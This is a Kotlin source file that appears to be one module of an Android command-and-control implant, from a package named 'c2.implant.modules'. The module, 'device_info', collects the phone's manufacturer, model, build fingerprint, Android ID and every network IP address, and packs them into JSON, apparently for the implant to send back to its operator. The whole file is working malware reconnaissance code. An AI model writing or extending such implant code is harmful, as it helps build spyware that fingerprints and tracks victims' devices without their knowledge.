package com.c2.implant.modules

import android.content.Context
import android.os.Build
import android.provider.Settings
import kotlinx.serialization.json.*
import java.net.NetworkInterface
import java.util.Collections

class DeviceInfoModule : Module {
    override val name = "device_info"

    override suspend fun execute(ctx: Context,
                                 args: JsonObject): JsonObject {
        return try {
            buildJsonObject {
                put("status", "ok")
                put("manufacturer", Build.MANUFACTURER)
                put("model", Build.MODEL)
                put("brand", Build.BRAND)
                put("device", Build.DEVICE)
                put("product", Build.PRODUCT)
                put("hardware", Build.HARDWARE)
                put("sdk", Build.VERSION.SDK_INT)
                put("release", Build.VERSION.RELEASE)
                put("fingerprint", Build.FINGERPRINT)
                put("android_id", Settings.Secure.getString(
                    ctx.contentResolver, Settings.Secure.ANDROID_ID) ?: "")
                put("ip_addresses", JsonArray(
                    Collections.list(NetworkInterface.getNetworkInterfaces())
                        .flatMap { ni -> Collections.list(ni.inetAddresses) }
                        .map { it.hostAddress ?: "" }
                        .filter { it.isNotBlank() }
                        .map { JsonPrimitive(it) }
                ))
            }
        } catch (t: Throwable) {
            buildJsonObject {
                put("status", "error")
                put("error", "info_failed:${t.message}")
            }
        }
    }
}
